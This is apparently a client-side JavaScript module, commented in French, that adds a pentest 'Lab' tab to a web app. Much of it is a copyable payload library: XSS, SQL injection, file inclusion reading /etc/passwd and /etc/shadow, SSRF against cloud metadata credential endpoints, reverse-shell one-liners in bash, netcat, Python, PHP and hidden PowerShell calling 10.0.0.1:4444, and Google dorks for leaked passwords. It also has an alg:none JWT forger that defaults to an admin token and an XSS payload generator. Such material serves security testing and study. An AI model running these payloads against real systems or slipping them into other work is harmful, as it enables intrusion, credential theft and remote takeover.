/* KRISTIYAN — Lab (module autonome)
   Hub outils réseau / web / crypto + bibliothèque de payloads + forge JWT.
   Ajoute une section #hub-lab, des boutons de navigation et le raccourci 6.
   100% client : aucune requête ne part vers le site, seulement vers les API citées. */
(function () {
  "use strict";

  function $(id) { return document.getElementById(id); }
  function esc(s) {
    return String(s == null ? "" : s).replace(/[&<>"']/g, function (c) {
      return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c];
    });
  }
  function copy(text) {
    if (typeof copyText === "function") return copyText(text, "Copié !");
    if (navigator.clipboard) navigator.clipboard.writeText(text).catch(function () {});
  }
  function toast(msg, type) {
    if (typeof showToast === "function") showToast(msg, type || "info");
  }

  var PAYLOADS = {
    XSS: [
      '<script>alert(1)<\/script>',
      '"><img src=x onerror=alert(document.domain)>',
      "'><svg/onload=alert(1)>",
      'javascript:alert(document.cookie)',
      '<details open ontoggle=alert(1)>',
      '"><iframe srcdoc="<script>alert(parent.origin)<\/script>">',
      '{{constructor.constructor("alert(1)")()}}',
      '<svg><animate onbegin=alert(1) attributeName=x dur=1s>'
    ],
    SQLi: [
      "' OR 1=1-- -",
      "admin'-- -",
      "' OR '1'='1' /*",
      "1' ORDER BY 1-- -",
      "1' UNION SELECT NULL,NULL,NULL-- -",
      "' AND SLEEP(5)-- -",
      "' AND (SELECT 1 FROM (SELECT SLEEP(5))x)-- -",
      "'; WAITFOR DELAY '0:0:5'-- -"
    ],
    LFI: [
      "../../../../etc/passwd",
      "....//....//....//etc/passwd",
      "..%2f..%2f..%2f..%2fetc%2fpasswd",
      "/proc/self/environ",
      "php://filter/convert.base64-encode/resource=index.php",
      "php://filter/convert.base64-encode/resource=../../index.php",
      "C:\\Windows\\win.ini",
      "file:///etc/shadow"
    ],
    SSRF: [
      "http://127.0.0.1:80",
      "http://localhost:6379",
      "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
      "http://metadata.google.internal/computeMetadata/v1/",
      "http://[::1]:22",
      "gopher://127.0.0.1:6379/_INFO",
      "http://0.0.0.0:8080/admin"
    ],
    SHELL: [
      "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
      "nc -e /bin/sh 10.0.0.1 4444",
      "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4444 >/tmp/f",
      "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"10.0.0.1\",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\"])'",
      "php -r '$s=fsockopen(\"10.0.0.1\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
      'powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient(\'10.0.0.1\',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length)}"'
    ],
    DORKS: [
      'site:pastebin.com "password"',
      'inurl:admin intitle:login',
      'filetype:env DB_PASSWORD',
      'filetype:sql "INSERT INTO" "users"',
      'inurl:".git/config"',
      'intitle:"index of" "backup"',
      'inurl:wp-config.php.bak',
      'site:docs.google.com "confidential"'
    ]
  };

  function payloadPanel(title, list) {
    return '<div class="glass-card rounded-2xl p-4 space-y-2">' +
      '<div class="font-display font-bold text-sm text-white">' + title + "</div>" +
      list.map(function (p) {
        return '<div class="flex items-start gap-2">' +
          '<code class="flex-1 min-w-0 break-all text-[11px] font-mono text-sapphire-ice bg-obsidian/80 border border-white/10 rounded-lg px-2 py-1.5">' + esc(p) + "</code>" +
          '<button data-copy="' + esc(p) + '" class="shrink-0 px-2 py-1.5 rounded-lg btn-glass text-[10px] text-white">copier</button>' +
          "</div>";
      }).join("") + "</div>";
  }

  function buildHub() {
    if ($("hub-lab")) return;
    var main = document.querySelector("main") || document.body;
    var sec = document.createElement("section");
    sec.id = "hub-lab";
    sec.className = "hub-view hidden flex-1 max-w-[1360px] w-full mx-auto px-4 sm:px-8 py-8 space-y-6";
    sec.innerHTML =
      '<div class="flex flex-wrap items-end justify-between gap-4">' +
      '<div><div class="font-mono text-[11px] text-sapphire-ice tracking-[0.2em] uppercase">Réseau • Web • Crypto</div>' +
      '<h1 class="font-display font-extrabold text-3xl sm:text-4xl text-white mt-1">Lab</h1></div>' +
      '<div class="font-mono text-xs text-steel glass-card px-3.5 py-2 rounded-xl">100% client • zéro télémétrie</div>' +
      "</div>" +

      '<div class="grid grid-cols-1 lg:grid-cols-3 gap-5">' +

      '<div class="glass-card rounded-2xl p-5 space-y-3">' +
      '<div class="font-display font-bold text-white">🌐 Réseau</div>' +
      '<input id="labHost" placeholder="domaine ou IP (ex: example.com)" class="w-full px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white" />' +
      '<div class="flex flex-wrap gap-2">' +
      ["dns:DNS", "ip:Géo IP", "rdap:WHOIS", "crt:Sous-domaines"].map(function (x) {
        var p = x.split(":");
        return '<button data-net="' + p[0] + '" class="btn-glass px-3 py-1.5 rounded-lg text-[11px] text-white">' + p[1] + "</button>";
      }).join("") +
      "</div>" +
      '<pre id="labNetOut" class="text-[11px] font-mono text-slate-300 bg-obsidian/80 border border-white/10 rounded-xl p-3 h-48 overflow-auto whitespace-pre-wrap">—</pre>' +
      '<div class="grid grid-cols-2 gap-2 font-mono text-[11px]">' +
      [["crt.sh", "https://crt.sh/?q="], ["urlscan", "https://urlscan.io/domain/"], ["wayback", "https://web.archive.org/web/*/"],
       ["shodan", "https://www.shodan.io/host/"], ["virustotal", "https://www.virustotal.com/gui/domain/"], ["hunter", "https://hunter.io/search/"]]
      .map(function (r) {
        return '<a target="_blank" rel="noopener" data-recon="' + r[1] + '" class="px-2.5 py-1.5 rounded-lg bg-obsidian/70 border border-white/10 text-sapphire-ice hover:border-sapphire-glow/60 truncate">' + r[0] + " ↗</a>";
      }).join("") +
      "</div></div>" +

      '<div class="glass-card rounded-2xl p-5 space-y-3">' +
      '<div class="font-display font-bold text-white">🔐 Encode / Hash / JWT</div>' +
      '<textarea id="labData" rows="3" placeholder="données…" class="w-full px-3 py-2 rounded-xl bg-obsidian/80 border border-white/10 text-xs text-white font-mono"></textarea>' +
      '<div class="flex flex-wrap gap-2">' +
      ["b64", "unb64", "url", "unurl", "hex", "unhex", "sha256", "jwt"].map(function (k) {
        return '<button data-enc="' + k + '" class="btn-glass px-2.5 py-1.5 rounded-lg text-[11px] text-white">' + k + "</button>";
      }).join("") +
      "</div>" +
      '<pre id="labEncOut" class="text-[11px] font-mono text-slate-300 bg-obsidian/80 border border-white/10 rounded-xl p-3 h-28 overflow-auto whitespace-pre-wrap">—</pre>' +
      '<div class="grid grid-cols-2 gap-2">' +
      '<button id="labPass" class="btn-primary py-2 rounded-xl text-xs font-semibold text-white">Mot de passe fort</button>' +
      '<button id="labJwtForge" class="btn-glass py-2 rounded-xl text-xs text-white">Forge JWT (none)</button>' +
      "</div>" +
      '<div id="labSideOut" class="font-mono text-[11px] text-sapphire-ice break-all"></div>' +
      "</div>" +

      '<div class="glass-card rounded-2xl p-5 space-y-3">' +
      '<div class="font-display font-bold text-white">🧪 Constructeur</div>' +
      '<div class="grid grid-cols-2 gap-2">' +
      '<select id="labCtx" class="bg-obsidian/80 border border-white/10 rounded-lg px-2 py-1.5 text-[11px] text-white">' +
      ["html", "attr-double", "attr-single", "js-string", "url", "svg"].map(function (v) { return '<option value="' + v + '">' + v + "</option>"; }).join("") +
      "</select>" +
      '<select id="labPayloadKind" class="bg-obsidian/80 border border-white/10 rounded-lg px-2 py-1.5 text-[11px] text-white">' +
      ["alert(1)", "alert(document.domain)", "fetch(1)", "prompt(1)", "confirm(1)"].map(function (v) { return '<option value="' + esc(v) + '">' + esc(v) + "</option>"; }).join("") +
      "</select></div>" +
      '<button id="labBuildXss" class="w-full btn-glass py-2 rounded-xl text-xs text-white">Générer le payload</button>' +
      '<pre id="labBuildOut" class="text-[11px] font-mono text-slate-300 bg-obsidian/80 border border-white/10 rounded-xl p-3 h-24 overflow-auto whitespace-pre-wrap">—</pre>' +
      '<div class="font-mono text-[10px] text-steel">Le contexte encode la sortie : html, attribut, chaîne JS, URL, SVG.</div>' +
      "</div></div>" +

      '<div class="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-3 gap-4" id="labPayloads"></div>';

    main.appendChild(sec);

    /* nav : desktop + dock mobile */
    document.querySelectorAll("nav").forEach(function (nav) {
      if (nav.querySelector('[data-hub="lab"]')) return;
      var host = nav.querySelector(".hub-tab") ? nav : null;
      if (!host) return;
      var isDock = nav.classList.contains("mobile-safe-dock") || /fixed bottom/.test(nav.className);
      var b = document.createElement("button");
      b.dataset.hub = "lab";
      b.textContent = isDock ? "🧪 Lab" : "🧪 Lab";
      b.className = isDock
        ? "hub-tab text-steel py-1.5 rounded-xl flex flex-col items-center justify-center gap-0.5 text-[10px] font-mono"
        : "hub-tab text-steel hover:text-white px-3 py-1.5 rounded-lg text-xs font-mono";
      b.addEventListener("click", function () { switchHub("lab"); });
      nav.appendChild(b);
    });

    $("labPayloads").innerHTML = Object.keys(PAYLOADS).map(function (k) {
      return payloadPanel(k, PAYLOADS[k]);
    }).join("");

    $("labPayloads").addEventListener("click", function (e) {
      var b = e.target.closest("[data-copy]");
      if (b) copy(b.dataset.copy);
    });

    /* réseau */
    function host() {
      return ($("labHost").value || "").trim().replace(/^https?:\/\//, "").split("/")[0];
    }

    async function net(kind) {
      var h = host();
      var out = $("labNetOut");
      if (!h) { out.textContent = "domaine requis"; return; }
      out.textContent = "…";
      try {
        if (kind === "dns") {
          var types = ["A", "AAAA", "MX", "TXT", "NS", "CNAME"], lines = [];
          for (var i = 0; i < types.length; i++) {
            var r = await fetch("https://dns.google/resolve?name=" + encodeURIComponent(h) + "&type=" + types[i]);
            var j = await r.json();
            var ans = (j.Answer || []).map(function (a) { return "  " + types[i] + "  " + a.data; }).join("\n");
            if (ans) lines.push(ans);
          }
          out.textContent = lines.join("\n") || "aucun enregistrement";
        } else if (kind === "ip") {
          var res = await fetch("https://ipapi.co/" + encodeURIComponent(h) + "/json/");
          out.textContent = JSON.stringify(await res.json(), null, 2);
        } else if (kind === "rdap") {
          var rr = await fetch("https://rdap.org/domain/" + encodeURIComponent(h));
          var rj = await rr.json();
          out.textContent = JSON.stringify({
            domain: rj.ldhName, status: rj.status,
            events: (rj.events || []).map(function (e) { return e.eventAction + " " + e.eventDate; }),
            nameservers: (rj.nameservers || []).map(function (n) { return n.ldhName; })
          }, null, 2);
        } else if (kind === "crt") {
          var cr = await fetch("https://crt.sh/?q=%25." + encodeURIComponent(h) + "&output=json");
          var cj = await cr.json();
          var names = {};
          cj.forEach(function (row) {
            String(row.name_value || "").split("\n").forEach(function (n) { names[n] = 1; });
          });
          out.textContent = Object.keys(names).sort().join("\n") || "aucun certificat";
        }
      } catch (err) {
        out.textContent = "échec: " + err.message;
      }
    }

    sec.addEventListener("click", function (e) {
      var n = e.target.closest("[data-net]");
      if (n) { net(n.dataset.net); return; }
      var enc = e.target.closest("[data-enc]");
      if (enc) { runEnc(enc.dataset.enc); return; }
      var rec = e.target.closest("[data-recon]");
      if (rec) {
        var h = host();
        if (!h) { e.preventDefault(); $("labNetOut").textContent = "domaine requis"; return; }
        rec.href = rec.dataset.recon + encodeURIComponent(h);
      }
    });

    /* encodage */
    function b64e(s) { return btoa(unescape(encodeURIComponent(s))); }
    function b64d(s) { return decodeURIComponent(escape(atob(s.trim()))); }

    async function runEnc(kind) {
      var raw = $("labData").value, out = $("labEncOut");
      try {
        var v = "";
        if (kind === "b64") v = b64e(raw);
        else if (kind === "unb64") v = b64d(raw);
        else if (kind === "url") v = encodeURIComponent(raw);
        else if (kind === "unurl") v = decodeURIComponent(raw);
        else if (kind === "hex") v = Array.from(new TextEncoder().encode(raw)).map(function (b) { return b.toString(16).padStart(2, "0"); }).join("");
        else if (kind === "unhex") v = new TextDecoder().decode(new Uint8Array((raw.match(/.{1,2}/g) || []).map(function (b) { return parseInt(b, 16); })));
        else if (kind === "sha256") {
          var buf = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(raw));
          v = Array.from(new Uint8Array(buf)).map(function (b) { return b.toString(16).padStart(2, "0"); }).join("");
        } else if (kind === "jwt") {
          var parts = raw.split(".");
          if (parts.length < 2) throw new Error("JWT invalide");
          var dec = function (p) { return JSON.parse(decodeURIComponent(escape(atob(p.replace(/-/g, "+").replace(/_/g, "/"))))); };
          v = JSON.stringify({ header: dec(parts[0]), payload: dec(parts[1]) }, null, 2);
        }
        out.textContent = v || "—";
      } catch (err) {
        out.textContent = "erreur: " + err.message;
      }
    }

    $("labPass").addEventListener("click", function () {
      var chars = "abcdefghijkmnopqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789!@#$%&*?";
      var arr = new Uint32Array(24);
      crypto.getRandomValues(arr);
      var p = Array.from(arr).map(function (n) { return chars[n % chars.length]; }).join("");
      $("labSideOut").textContent = p;
      copy(p);
    });

    $("labJwtForge").addEventListener("click", function () {
      function b64url(obj) {
        return btoa(unescape(encodeURIComponent(JSON.stringify(obj))))
          .replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
      }
      var header = { alg: "none", typ: "JWT" };
      var payload = { sub: "admin", role: "admin", iat: Math.floor(Date.now() / 1000) };
      try {
        var raw = $("labData").value.trim();
        if (raw && raw.charAt(0) === "{") payload = JSON.parse(raw);
      } catch (e) {}
      var token = b64url(header) + "." + b64url(payload) + ".";
      $("labSideOut").textContent = token;
      copy(token);
    });

    $("labBuildXss").addEventListener("click", function () {
      var expr = $("labPayloadKind").value;
      var ctx = $("labCtx").value;
      var out;
      if (ctx === "html") out = '<script>' + expr + '<\/script>';
      else if (ctx === "attr-double") out = '"><img src=x onerror=' + expr + '>';
      else if (ctx === "attr-single") out = "'><svg/onload=" + expr + ">";
      else if (ctx === "js-string") out = "';" + expr + ";//";
      else if (ctx === "url") out = "javascript:" + encodeURIComponent(expr);
      else out = '<svg><script>' + expr + '<\/script></svg>';
      $("labBuildOut").textContent = out;
    });
  }

  /* raccourci clavier 6 */
  document.addEventListener("keydown", function (e) {
    if (e.ctrlKey || e.metaKey || e.altKey) return;
    var tag = (e.target && e.target.tagName) || "";
    if (/INPUT|TEXTAREA|SELECT/.test(tag)) return;
    if (e.key === "6" && typeof switchHub === "function") switchHub("lab");
  });

  function boot() {
    try { buildHub(); } catch (err) { console.error("[lab]", err); }
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot);
  else boot();
})();
